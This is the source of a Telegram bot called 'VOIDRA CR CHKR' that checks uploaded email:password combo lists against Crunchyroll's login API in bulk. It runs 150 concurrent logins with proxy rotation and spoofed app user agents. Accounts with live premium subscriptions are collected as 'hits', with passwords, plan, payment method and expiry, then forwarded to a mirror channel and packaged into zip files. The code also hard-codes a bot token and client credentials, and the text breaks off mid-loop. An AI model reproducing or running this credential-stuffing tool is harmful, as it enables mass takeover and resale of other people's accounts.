# ============================================================
#   VOIDRA CR CHKR — FULL FEATURE EDITION
#   aiogram 3.x + aiohttp + aiosqlite
# ============================================================

import asyncio
import aiohttp
import aiosqlite
import uuid
import random
import io
import zipfile
import logging
import json
from datetime import datetime, timezone
from typing import Any

from aiogram import Bot, Dispatcher, F, Router, BaseMiddleware
from aiogram.filters import Command
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile
)
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties

# ============ CONFIG ============
BOT_TOKEN     = "8822218603:AAESNASK6Xd8ql0dh9bnSO785vZQG9IJKto"
ADMIN_IDS     = {7734153365}
MAX_CONCURRENT = 150
MAX_RETRIES    = 3
PROXIES        = []

CREDS = {
    "client_id":     "ajcylfwdtjjtq7qpgks3",
    "client_secret": "oKoU8DMZW7SAaQiGzUEdTQG4IimkL8I_",
}

USER_AGENTS = [
    "Crunchyroll/deviceType: Android; appVersion: 4.10.0; osVersion: 12",
    "Crunchyroll/deviceType: Android; appVersion: 4.11.0; osVersion: 13",
    "Crunchyroll/deviceType: Android; appVersion: 4.12.0; osVersion: 14",
]

# New working API endpoints (2024-2025)
API_BASE = "https://beta-api.crunchyroll.com"
AUTH_URL = f"{API_BASE}/auth/v1/token"
ME_URL = f"{API_BASE}/accounts/v1/me"
SUBS_URL = f"{API_BASE}/subs/v3/subscriptions/{{account_id}}"
BENEFITS_URL = f"{API_BASE}/subs/v1/subscriptions/{{external_id}}/benefits"
PROFILE_URL = f"{API_BASE}/accounts/v1/me/profile"
PLAYBACK_URL = f"{API_BASE}/playback/v3/playback"

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("voidra-cr")

bot = Bot(BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher()
router = Router()

# ============ DB INIT ============
async def init_db():
    async with aiosqlite.connect("voidra.db") as db:
        await db.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY,
            username TEXT,
            daily_limit INTEGER DEFAULT 50,
            used_today INTEGER DEFAULT 0,
            last_reset DATE DEFAULT (DATE('now')),
            is_banned INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS admins (user_id INTEGER PRIMARY KEY);
        CREATE TABLE IF NOT EXISTS check_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER,
            total_checked INTEGER,
            premium_hits INTEGER,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
        );
        CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);
        CREATE TABLE IF NOT EXISTS force_join (
            channel_id INTEGER PRIMARY KEY,
            channel_name TEXT,
            invite_link TEXT
        );
        """)
        await db.commit()

async def get_user(uid):
    async with aiosqlite.connect("voidra.db") as db:
        async with db.execute("SELECT * FROM users WHERE user_id=?", (uid,)) as c:
            return await c.fetchone()

async def ensure_user(uid, uname):
    if not await get_user(uid):
        async with aiosqlite.connect("voidra.db") as db:
            await db.execute("INSERT INTO users (user_id, username) VALUES (?,?)", (uid, uname))
            await db.commit()

async def get_setting(key):
    async with aiosqlite.connect("voidra.db") as db:
        async with db.execute("SELECT value FROM settings WHERE key=?", (key,)) as c:
            r = await c.fetchone()
            return r[0] if r else None

async def set_setting(key, val):
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute(
            "INSERT INTO settings(key,value) VALUES(?,?) "
            "ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, val))
        await db.commit()

async def del_setting(key):
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute("DELETE FROM settings WHERE key=?", (key,))
        await db.commit()

async def add_fjoin(cid, name, link):
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute(
            "INSERT OR REPLACE INTO force_join(channel_id,channel_name,invite_link) VALUES(?,?,?)",
            (cid, name, link))
        await db.commit()

async def del_fjoin(cid):
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute("DELETE FROM force_join WHERE channel_id=?", (cid,))
        await db.commit()

async def list_fjoin():
    async with aiosqlite.connect("voidra.db") as db:
        async with db.execute("SELECT channel_id,channel_name,invite_link FROM force_join") as c:
            return await c.fetchall()

async def reset_daily_limits():
    while True:
        now = datetime.now()
        if now.hour == 0 and now.minute == 0:
            async with aiosqlite.connect("voidra.db") as db:
                await db.execute(
                    "UPDATE users SET used_today=0, last_reset=DATE('now') WHERE last_reset<DATE('now')")
                await db.commit()
            log.info("Daily limits reset")
        await asyncio.sleep(60)

# ============ NEW CRUNCHYROLL CHECKER (FIXED LOGIC) ============
async def _auth(session, email, password, proxy):
    device_id  = str(uuid.uuid4())
    session_id = str(uuid.uuid4())
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "etp-anonymous-id": session_id,
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json",
    }
    data = {
        "grant_type": "password",
        "username": email,
        "password": password,
        "scope": "offline_access",
        "client_id": CREDS["client_id"],
        "client_secret": CREDS["client_secret"],
        "device_type": "Python",
        "device_id": device_id,
        "device_name": "VoidraChecker",
    }
    async with session.post(AUTH_URL, data=data, headers=headers, proxy=proxy, timeout=30) as r:
        if r.status == 200:
            return await r.json(), session_id
        return None, session_id

async def _get_profile(session, token, session_id, proxy):
    h = {"Authorization": f"Bearer {token}", "etp-anonymous-id": session_id, "Accept": "application/json"}
    async with session.get(ME_URL, headers=h, proxy=proxy, timeout=30) as r:
        if r.status == 200:
            return await r.json()
        return {}

async def _get_benefits(session, token, session_id, ext_id, proxy):
    h = {"Authorization": f"Bearer {token}", "etp-anonymous-id": session_id, "Accept": "application/json"}
    url = BENEFITS_URL.format(external_id=ext_id)
    async with session.get(url, headers=h, proxy=proxy, timeout=30) as r:
        if r.status == 200:
            return await r.json()
        return {}

async def _get_sub(session, token, session_id, account_id, proxy):
    h = {"Authorization": f"Bearer {token}", "etp-anonymous-id": session_id, "Accept": "application/json"}
    url = SUBS_URL.format(account_id=account_id)
    async with session.get(url, headers=h, proxy=proxy, timeout=30) as r:
        if r.status == 200:
            return await r.json()
        return {}

async def _get_playback(session, token, session_id, proxy):
    h = {"Authorization": f"Bearer {token}", "etp-anonymous-id": session_id, "Accept": "application/json"}
    async with session.get(PLAYBACK_URL, headers=h, proxy=proxy, timeout=30) as r:
        if r.status == 200:
            return await r.json()
        return {}

def _parse_days(exp_str):
    if not exp_str:
        return 0
    try:
        exp = datetime.fromisoformat(exp_str.replace("Z", "+00:00"))
        now = datetime.now(timezone.utc)
        return max(0, (exp - now).days)
    except Exception:
        return 0

async def check_account(session, email, password, proxy, sem):
    async with sem:
        for attempt in range(MAX_RETRIES):
            try:
                auth, session_id = await _auth(session, email, password, proxy)
                if not auth:
                    if attempt < MAX_RETRIES - 1:
                        await asyncio.sleep(2 ** attempt)
                        continue
                    return {"status": "BAD", "email": email, "password": password}

                token = auth.get("access_token")
                account_id = auth.get("account_id")
                if not token or not account_id:
                    return {"status": "BAD", "email": email, "password": password}

                profile = await _get_profile(session, token, session_id, proxy)
                ext_id = profile.get("external_id", account_id)

                benefits = await _get_benefits(session, token, session_id, ext_id, proxy)
                items = benefits.get("items", [])

                base = {
                    "email": email,
                    "password": password,
                    "username": profile.get("username", "N/A"),
                    "verified": profile.get("email_verified", False),
                    "created": (profile.get("created") or "")[:10],
                    "account_id": account_id,
                }

                if not items:
                    base["status"] = "FREE"
                    return base

                active_items = [i for i in items if i.get("active")]
                b = active_items[0] if active_items else items[0]

                sub = await _get_sub(session, token, session_id, account_id, proxy)
                expiry = sub.get("expiration_date") or b.get("benefit_ends") or ""
                days = _parse_days(expiry)

                base.update({
                    "status": "PREMIUM",
                    "plan": (b.get("benefit") or "Unknown").replace("_", " ").title(),
                    "product": (sub.get("product") or "N/A").replace("_", " ").title(),
                    "active": b.get("active", False),
                    "country": b.get("subscription_country", "N/A"),
                    "expiry": expiry[:10] if expiry else "N/A",
                    "days_left": days,
                    "auto_renew": sub.get("recurring", False),
                    "payment_method": sub.get("payment_method_type", "N/A"),
                })
                return base
            except Exception as e:
                log.debug(f"check error {email}: {e}")
                await asyncio.sleep(2 ** attempt)
        return {"status": "BAD", "email": email, "password": password}

# ============ FORCE JOIN MIDDLEWARE ============
async def check_membership(uid):
    if uid in ADMIN_IDS:
        return True, []
    channels = await list_fjoin()
    if not channels:
        return True, []
    missing = []
    for cid, name, link in channels:
        try:
            m = await bot.get_chat_member(cid, uid)
            if m.status in ("left", "kicked"):
                missing.append((cid, name, link))
        except Exception:
            missing.append((cid, name, link))
    return len(missing) == 0, missing

class ForceJoinMiddleware(BaseMiddleware):
    async def __call__(self, handler, event: Message, data):
        if not isinstance(event, Message):
            return await handler(event, data)
        if event.chat.type != "private":
            return await handler(event, data)
        uid = event.from_user.id
        ok, missing = await check_membership(uid)
        if ok:
            return await handler(event, data)

        text = "⚠️ <b>Access Denied</b>\n\nBot use karne ke liye pehle yeh channel(s) join karein:\n\n"
        buttons = []
        for i, (cid, name, link) in enumerate(missing, 1):
            text += f"{i}. <b>{name}</b>\n"
            if link:
                buttons.append([InlineKeyboardButton(text=f"📢 Join {name}", url=link)])
        buttons.append([InlineKeyboardButton(text="✅ Verify / Joined", callback_data="fjoin_verify")])
        await event.answer(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=buttons))

@router.callback_query(F.data == "fjoin_verify")
async def fjoin_verify_cb(cb: CallbackQuery):
    ok, missing = await check_membership(cb.from_user.id)
    if ok:
        await cb.message.edit_text(
            "✅ <b>Verified!</b>\n\nAb aap bot use kar sakte hain.\n"
            "Commands: /start, /myplan"
        )
    else:
        names = "\n".join(f"• {n}" for _, n, _ in missing)
        await cb.answer(f"❌ Abhi bhi {len(missing)} channel join nahi kiya:\n{names}", show_alert=True)

# ============ USER COMMANDS ============
@router.message(Command("start"))
async def start_cmd(msg: Message):
    await ensure_user(msg.from_user.id, msg.from_user.username)
    await msg.answer(
        "🤖 <b>VOIDRA CR CHKR</b>\n\n"
        "📤 <b>User Commands:</b>\n"
        "/start  — Start\n"
        "/myplan — Check remaining limit\n\n"
        "📊 <code>user:pass</code> format wali .txt file bhejein bulk check ke liye."
    )

@router.message(Command("myplan"))
async def myplan_cmd(msg: Message):
    await ensure_user(msg.from_user.id, msg.from_user.username)
    u = await get_user(msg.from_user.id)
    limit, used = u[2], u[3]
    await msg.answer(
        f"📊 <b>Your Plan</b>\n\n"
        f"Daily Limit: <code>{limit}</code>\n"
        f"Used Today:  <code>{used}</code>\n"
        f"Remaining:   <code>{max(0, limit-used)}</code>"
    )

# ============ ADMIN — LIMITS / BAN ============
@router.message(Command("addlimit"))
async def addlimit_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    p = msg.text.split()
    if len(p) != 3:
        return await msg.answer("Usage: /addlimit &lt;user_id&gt; &lt;extra&gt;")
    try:
        uid, extra = int(p[1]), int(p[2])
    except Exception:
        return await msg.answer("❌ Invalid numbers.")
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute("UPDATE users SET daily_limit=daily_limit+? WHERE user_id=?", (extra, uid))
        await db.commit()
    await msg.answer(f"✅ Added {extra} checks to <code>{uid}</code>")

@router.message(Command("setlimit"))
async def setlimit_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    p = msg.text.split()
    if len(p) != 3:
        return await msg.answer("Usage: /setlimit &lt;user_id&gt; &lt;number&gt;")
    try:
        uid, num = int(p[1]), int(p[2])
    except Exception:
        return await msg.answer("❌ Invalid numbers.")
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute("UPDATE users SET daily_limit=? WHERE user_id=?", (num, uid))
        await db.commit()
    await msg.answer(f"✅ Limit for <code>{uid}</code> set to {num}")

@router.message(Command("resetlimit"))
async def resetlimit_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    p = msg.text.split()
    if len(p) != 2:
        return await msg.answer("Usage: /resetlimit &lt;user_id&gt;")
    try:
        uid = int(p[1])
    except Exception:
        return await msg.answer("❌ Invalid ID.")
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute("UPDATE users SET used_today=0 WHERE user_id=?", (uid,))
        await db.commit()
    await msg.answer(f"✅ Reset daily counter for <code>{uid}</code>")

@router.message(Command("ban"))
async def ban_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    p = msg.text.split()
    if len(p) != 2:
        return await msg.answer("Usage: /ban &lt;user_id&gt;")
    try:
        uid = int(p[1])
    except Exception:
        return await msg.answer("❌ Invalid ID.")
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute("UPDATE users SET is_banned=1 WHERE user_id=?", (uid,))
        await db.commit()
    await msg.answer(f"✅ User <code>{uid}</code> banned.")

@router.message(Command("unban"))
async def unban_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    p = msg.text.split()
    if len(p) != 2:
        return await msg.answer("Usage: /unban &lt;user_id&gt;")
    try:
        uid = int(p[1])
    except Exception:
        return await msg.answer("❌ Invalid ID.")
    async with aiosqlite.connect("voidra.db") as db:
        await db.execute("UPDATE users SET is_banned=0 WHERE user_id=?", (uid,))
        await db.commit()
    await msg.answer(f"✅ User <code>{uid}</code> unbanned.")

@router.message(Command("userinfo"))
async def userinfo_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    p = msg.text.split()
    if len(p) != 2:
        return await msg.answer("Usage: /userinfo &lt;user_id&gt;")
    try:
        uid = int(p[1])
    except Exception:
        return await msg.answer("❌ Invalid ID.")
    u = await get_user(uid)
    if not u:
        return await msg.answer("❌ User not found.")
    async with aiosqlite.connect("voidra.db") as db:
        async with db.execute(
            "SELECT COUNT(*),COALESCE(SUM(total_checked),0),COALESCE(SUM(premium_hits),0) "
            "FROM check_logs WHERE user_id=?", (uid,)) as c:
            cnt, tot, hits = await c.fetchone()
    await msg.answer(
        f"👤 <b>User Info</b>\n\n"
        f"ID: <code>{u[0]}</code>\n"
        f"Username: @{u[1] or 'N/A'}\n"
        f"Daily Limit: <code>{u[2]}</code>\n"
        f"Used Today:  <code>{u[3]}</code>\n"
        f"Banned: {'✅ Yes' if u[5] else '❌ No'}\n\n"
        f"Total Checks: <code>{cnt}</code>\n"
        f"Total Accounts: <code>{tot}</code>\n"
        f"Total Hits: <code>{hits}</code>"
    )

# ============ ADMIN — STATS / BROADCAST ============
@router.message(Command("stats"))
async def stats_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    async with aiosqlite.connect("voidra.db") as db:
        async def q(sql):
            async with db.execute(sql) as c:
                r = await c.fetchone()
                return r[0] or 0
        total_users = await q("SELECT COUNT(*) FROM users")
        banned      = await q("SELECT COUNT(*) FROM users WHERE is_banned=1")
        total_chk   = await q("SELECT COUNT(*) FROM check_logs")
        total_acc   = await q("SELECT COALESCE(SUM(total_checked),0) FROM check_logs")
        total_hits  = await q("SELECT COALESCE(SUM(premium_hits),0) FROM check_logs")
        today_chk   = await q("SELECT COUNT(*) FROM check_logs WHERE DATE(timestamp)=DATE('now')")
        today_hits  = await q("SELECT COALESCE(SUM(premium_hits),0) FROM check_logs WHERE DATE(timestamp)=DATE('now')")
    await msg.answer(
        f"📊 <b>VOIDRA CR CHKR — Statistics</b>\n\n"
        f"👥 Total Users:    <code>{total_users}</code>\n"
        f"🚫 Banned Users:   <code>{banned}</code>\n"
        f"🔄 Total Checks:   <code>{total_chk}</code>\n"
        f"📁 Total Accounts: <code>{total_acc}</code>\n"
        f"👑 Total Hits:     <code>{total_hits}</code>\n\n"
        f"📅 <b>Today</b>\n"
        f"🔄 Checks: <code>{today_chk}</code>\n"
        f"👑 Hits:   <code>{today_hits}</code>"
    )

@router.message(Command("broadcast"))
async def broadcast_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    if not msg.reply_to_message:
        return await msg.answer("📢 Kisi message ko reply karke /broadcast bhejein.")
    async with aiosqlite.connect("voidra.db") as db:
        async with db.execute("SELECT user_id FROM users WHERE is_banned=0") as c:
            users = await c.fetchall()
    sent = failed = 0
    status = await msg.answer(f"⏳ Broadcasting to {len(users)} users...")
    for (uid,) in users:
        try:
            await msg.reply_to_message.copy_to(uid)
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)
    await status.edit_text(f"✅ <b>Broadcast Complete</b>\n\n✔️ Sent: <code>{sent}</code>\n❌ Failed: <code>{failed}</code>")

# ============ ADMIN — MIRROR CHANNEL ============
async def verify_channel_access(cid):
    try:
        chat = await bot.get_chat(cid)
        if chat.type not in ("channel", "supergroup"):
            return False, "❌ Yeh channel/supergroup nahi hai."
        m = await bot.get_chat_member(cid, bot.id)
        if m.status not in ("administrator", "creator"):
            return False, "❌ Bot us channel mein <b>admin nahi hai</b>."
        return True, f"✅ Verified: <b>{chat.title}</b>"
    except Exception as e:
        return False, f"❌ Error: <code>{e}</code>"

@router.message(Command("setchannel"))
async def setchannel_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    cid = None
    if msg.reply_to_message and msg.reply_to_message.forward_from_chat:
        cid = msg.reply_to_message.forward_from_chat.id
    elif len(msg.text.split()) == 2:
        try:
            cid = int(msg.text.split()[1])
        except Exception:
            pass
    if not cid:
        return await msg.answer(
            "📖 <b>Usage:</b>\n"
            "Channel se message forward karein, reply karein <code>/setchannel</code>\n"
            "Ya: <code>/setchannel -1001234567890</code>")
    ok, m = await verify_channel_access(cid)
    if not ok:
        return await msg.answer(m)
    await set_setting("mirror_channel", str(cid))
    try:
        await bot.send_message(cid, "✅ <b>VOIDRA CR CHKR Connected</b> — Hits yahan mirror honge.")
    except Exception as e:
        return await msg.answer(f"⚠️ Saved but test failed: <code>{e}</code>")
    await msg.answer(f"{m}\n\n✅ Mirror channel set.\n🆔 <code>{cid}</code>")

# ============ ADMIN — FORCE JOIN CHANNELS ============
@router.message(Command("addfjoin"))
async def addfjoin_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    cid = None
    link = None
    if msg.reply_to_message and msg.reply_to_message.forward_from_chat:
        fc = msg.reply_to_message.forward_from_chat
        cid = fc.id
        if fc.username:
            link = f"https://t.me/{fc.username}"
    elif len(msg.text.split()) >= 2:
        try:
            cid = int(msg.text.split()[1])
            if len(msg.text.split()) >= 3:
                link = msg.text.split()[2]
        except Exception:
            pass
    if not cid:
        return await msg.answer(
            "📖 <b>Usage:</b>\n"
            "Channel message forward karein, reply <code>/addfjoin</code>\n"
            "Ya: <code>/addfjoin -1001234567890 https://t.me/+abc</code>")
    try:
        chat = await bot.get_chat(cid)
        m = await bot.get_chat_member(cid, bot.id)
        if m.status not in ("administrator", "creator"):
            return await msg.answer("❌ Bot us channel mein admin nahi hai.")
        if not link:
            try:
                inv = await bot.create_chat_invite_link(cid, member_limit=0)
                link = inv.invite_link
            except Exception:
                link = ""
        await add_fjoin(cid, chat.title, link or "")
        await msg.answer(
            f"✅ <b>Force Join Channel Added</b>\n\n"
            f"📢 {chat.title}\n🆔 <code>{cid}</code>\n🔗 {link or 'N/A'}")
    except Exception as e:
        await msg.answer(f"❌ Error: <code>{e}</code>")

@router.message(Command("listfjoin"))
async def listfjoin_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    chs = await list_fjoin()
    if not chs:
        return await msg.answer("ℹ️ Koi force-join channel nahi hai.")
    t = "📋 <b>Force Join Channels</b>\n\n"
    for i, (cid, n, l) in enumerate(chs, 1):
        t += f"{i}. <b>{n}</b>\n   🆔 <code>{cid}</code>\n   🔗 {l or 'N/A'}\n\n"
    await msg.answer(t, disable_web_page_preview=True)

# ============ ADMIN — UNIFIED CHANNEL PANEL ============
def build_channels_panel(mirror, fjoins):
    text = "📡 <b>VOIDRA CR CHKR — Channel Panel</b>\n━━━━━━━━━━━━━━━\n\n"
    buttons = []
    text += "🔷 <b>Mirror Channel</b> (hits forward hote hain)\n"
    if mirror:
        text += f"   🆔 <code>{mirror}</code>\n"
        buttons.append([InlineKeyboardButton(text="🗑 Remove Mirror Channel", callback_data="rm_mirror")])
    else:
        text += "   ❌ <i>Not set</i>\n"
    text += "\n🔶 <b>Force Join Channels</b>\n"
    if fjoins:
        for i, (cid, n, l) in enumerate(fjoins, 1):
            text += f"   {i}. <b>{n}</b>  🆔 <code>{cid}</code>\n"
            buttons.append([InlineKeyboardButton(text=f"🗑 Remove: {n}", callback_data=f"rm_fjoin_{cid}")])
    else:
        text += "   ❌ <i>None</i>\n"
    text += "\n━━━━━━━━━━━━━━━\n💡 <i>Remove ke liye button dabayein</i>"
    buttons.append([InlineKeyboardButton(text="🔄 Refresh", callback_data="channels_refresh")])
    return text, InlineKeyboardMarkup(inline_keyboard=buttons)

@router.message(Command("channels"))
async def channels_cmd(msg: Message):
    if msg.from_user.id not in ADMIN_IDS:
        return await msg.answer("⛔ Admin only.")
    mirror = await get_setting("mirror_channel")
    fjs = await list_fjoin()
    t, kb = build_channels_panel(mirror, fjs)
    await msg.answer(t, reply_markup=kb, disable_web_page_preview=True)

@router.callback_query(F.data == "channels_refresh")
async def channels_refresh_cb(cb: CallbackQuery):
    if cb.from_user.id not in ADMIN_IDS:
        return await cb.answer("⛔", show_alert=True)
    mirror = await get_setting("mirror_channel")
    fjs = await list_fjoin()
    t, kb = build_channels_panel(mirror, fjs)
    try:
        await cb.message.edit_text(t, reply_markup=kb, disable_web_page_preview=True)
    except Exception:
        pass
    await cb.answer("🔄 Refreshed")

@router.callback_query(F.data == "rm_mirror")
async def rm_mirror_cb(cb: CallbackQuery):
    if cb.from_user.id not in ADMIN_IDS:
        return await cb.answer("⛔", show_alert=True)
    mirror = await get_setting("mirror_channel")
    if not mirror:
        return await cb.answer("ℹ️ Koi channel nahi.", show_alert=True)
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="✅ Yes, Remove", callback_data="rm_mirror_confirm"),
        InlineKeyboardButton(text="❌ Cancel", callback_data="channels_refresh"),
    ]])
    await cb.message.edit_text(
        f"⚠️ <b>Confirm</b>\n\nMirror channel remove?\n🆔 <code>{mirror}</code>",
        reply_markup=kb)
    await cb.answer()

@router.callback_query(F.data == "rm_mirror_confirm")
async def rm_mirror_confirm_cb(cb: CallbackQuery):
    if cb.from_user.id not in ADMIN_IDS:
        return await cb.answer("⛔", show_alert=True)
    old = await get_setting("mirror_channel")
    await del_setting("mirror_channel")
    await cb.message.edit_text(f"✅ Mirror channel removed.\n🆔 <code>{old}</code>")
    await cb.answer("✅ Removed")

@router.callback_query(F.data.startswith("rm_fjoin_") & ~F.data.startswith("rm_fjoin_confirm_"))
async def rm_fjoin_cb(cb: CallbackQuery):
    if cb.from_user.id not in ADMIN_IDS:
        return await cb.answer("⛔", show_alert=True)
    try:
        cid = int(cb.data.replace("rm_fjoin_", ""))
    except Exception:
        return await cb.answer("❌", show_alert=True)
    chs = await list_fjoin()
    tgt = next((c for c in chs if c[0] == cid), None)
    if not tgt:
        return await cb.answer("ℹ️ Already removed.", show_alert=True)
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="✅ Yes, Remove", callback_data=f"rm_fjoin_confirm_{cid}"),
        InlineKeyboardButton(text="❌ Cancel", callback_data="channels_refresh"),
    ]])
    await cb.message.edit_text(
        f"⚠️ <b>Confirm</b>\n\nForce-join channel remove?\n\n"
        f"📢 <b>{tgt[1]}</b>\n🆔 <code>{cid}</code>",
        reply_markup=kb)
    await cb.answer()

@router.callback_query(F.data.startswith("rm_fjoin_confirm_"))
async def rm_fjoin_confirm_cb(cb: CallbackQuery):
    if cb.from_user.id not in ADMIN_IDS:
        return await cb.answer("⛔", show_alert=True)
    try:
        cid = int(cb.data.replace("rm_fjoin_confirm_", ""))
    except Exception:
        return await cb.answer("❌", show_alert=True)
    chs = await list_fjoin()
    tgt = next((c for c in chs if c[0] == cid), None)
    await del_fjoin(cid)
    name = tgt[1] if tgt else cid
    await cb.message.edit_text(
        f"✅ <b>Force Join Removed</b>\n\n📢 {name}\n🆔 <code>{cid}</code>")
    await cb.answer("✅ Removed")

# ============ HIT SENDERS (throttled) ============
async def hit_sender(queue, message, producer_done):
    while True:
        try:
            detail, _ = await asyncio.wait_for(queue.get(), timeout=1.0)
            try:
                await message.answer(detail, disable_web_page_preview=True)
            except Exception:
                pass
            await asyncio.sleep(1.5)
        except asyncio.TimeoutError:
            if producer_done.is_set() and queue.empty():
                break

async def mirror_sender(queue, channel_id, producer_done):
    while True:
        try:
            text = await asyncio.wait_for(queue.get(), timeout=1.0)
            try:
                await bot.send_message(channel_id, text, disable_web_page_preview=True)
            except Exception as e:
                log.warning(f"Mirror error: {e}")
            await asyncio.sleep(2.0)
        except asyncio.TimeoutError:
            if producer_done.is_set() and queue.empty():
                break

# ============ BULK CHECK HANDLER ============
@router.message(F.document)
async def handle_doc(msg: Message):
    uid = msg.from_user.id
    await ensure_user(uid, msg.from_user.username)
    user = await get_user(uid)
    if user[5]:
        return await msg.answer("⛔ You are banned.")
    remaining = float("inf") if uid in ADMIN_IDS else (user[2] - user[3])

    file = await bot.get_file(msg.document.file_id)
    content = (await bot.download_file(file.file_path)).decode("utf-8", errors="ignore")
    accounts = []
    for line in content.splitlines():
        if ":" in line:
            parts = line.strip().split(":", 1)
            if len(parts) == 2 and parts[0] and parts[1]:
                accounts.append(parts)
    if not accounts:
        return await msg.answer("❌ File empty or invalid format (user:pass per line).")
    if len(accounts) > remaining:
        return await msg.answer(
            f"❌ Limit exceeded! You have <b>{remaining}</b> checks left "
            f"but file has <b>{len(accounts)}</b> accounts.\nUse /myplan.")

    status_msg = await msg.answer(f"⏳ <b>VOIDRA CR CHKR</b> checking <b>{len(accounts)}</b> accounts...")

    mirror_raw = await get_setting("mirror_channel")
    mirror_channel = int(mirror_raw) if mirror_raw else None

    sem = asyncio.Semaphore(MAX_CONCURRENT)
    premium, free, bad = [], [], []

    hit_q  = asyncio.Queue()
    mir_q  = asyncio.Queue()
    prod_done = asyncio.Event()
    mir_done  = asyncio.Event()

    sender_task = asyncio.create_task(hit_sender(hit_q, msg, prod_done))
    mirror_task = asyncio.create_task(mirror_sender(mir_q, mirror_channel, mir_done)) if mirror_channel else None

    async def process(session, acc, proxy):
        r = await check_account(session, acc[0], acc[1], proxy, sem)
        e, p = r["email"], r["password"]
        if r["status"] == "PREMIUM":
            detail = (
                f"👑 <b>PREMIUM HIT</b>\n━━━━━━━━━━━━━\n"
                f"📧 <b>Email:</b> <code>{e}</code>\n"
                f"🔑 <b>Pass:</b> <code>{p}</code>\n"
                f"👤 <b>User:</b> {r.get('username','N/A')}\n"
                f"━━━━━━━━━━━━━\n"
                f"💎 <b>Plan:</b> {r.get('plan','N/A')}\n"
                f"📦 <b>Product:</b> {r.get('product','N/A')}\n"
                f"✅ <b>Active:</b> {r.get('active',False)}\n"
                f"🌍 <b>Country:</b> {r.get('country','N/A')}\n"
                f"📅 <b>Expiry:</b> {r.get('expiry','N/A')}\n"
                f"⏳ <b>Days Left:</b> {r.get('days_left','N/A')}\n"
                f"💳 <b>Payment:</b> {r.get('payment_method','N/A')}\n"
                f"🔁 <b>Auto-Renew:</b> {r.get('auto_renew',False)}\n"
                f"✉️ <b>Verified:</b> {r.get('verified',False)}\n"
                f"🗓 <b>Created:</b> {r.get('created','N/A')}"
            )
            zline = (
                f"{e}:{p} | Plan: {r.get('plan','N/A')} | "
                f"Product: {r.get('product','N/A')} | "
                f"Country: {r.get('country','N/A')} | "
                f"Expiry: {r.get('expiry','N/A')} | "
                f"Days: {r.get('days_left','N/A')} | "
                f"Payment: {r.get('payment_method','N/A')} | "
                f"AutoRenew: {r.get('auto_renew',False)} | "
                f"Verified: {r.get('verified',False)}"
            )
            premium.append(zline)
            await hit_q.put((detail, zline))
            if mirror_channel:
                await mir_q.put(detail)
        elif r["status"] == "FREE":
            free.append(f"{e}:{p} | User: {r.get('username','N/A')} | Verified: {r.get('verified',False)}")
        else:
            bad.append(f"{e}:{p}")

    async with aiohttp.ClientSession() as session:
        tasks = []
        for i, acc in enumerate(accounts):
            proxy = PROXIES[i % len(PROXIES)] if PROXIES else None
            tasks.append(asyncio.create_task(process(session, acc, proxy)))
        await asyncio.gather(*tasks)

    prod_done.set()
    await sender_task
    if mirror_task:
        mir_done.set()
        await mirror_task

    async with aiosqlite.connect("voidra.db") as db:
        if uid not in ADMIN_IDS:
            await db.execute("UPDATE users SET used_today=used_today+? WHERE user_id=?",
                             (len(accounts), uid))
        await db.execute("INSERT INTO check_logs(user_id,total_checked,premium_hits) VALUES(?,?,?)",
                         (uid, len(accounts), len(premium)))
        await db.commit()

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if premium:
            zf.writestr("hits/premium_hits.txt", "\n".join(premium))
            plans = {}
            for l in premium:
                plan = next((p.replace("Plan:", "").strip() for p in l.split("|") if "Plan:" in p), "Unknown")
                plans.setdefault(plan.replace(" ", "_").replace("/", "_"), []).append(l)
            for p, lines in plans.items():
                zf.writestr(f"hits/by_plan/{p}.txt", "\n".join(lines))
            countries = {}
            for l in premium:
                cc = next((p.replace("Country:", "").strip() for p in l.split("|") if "Country:" in p), "Unknown")
                countries.setdefault(cc, []).append(l)
            for c, lines in countries.items():
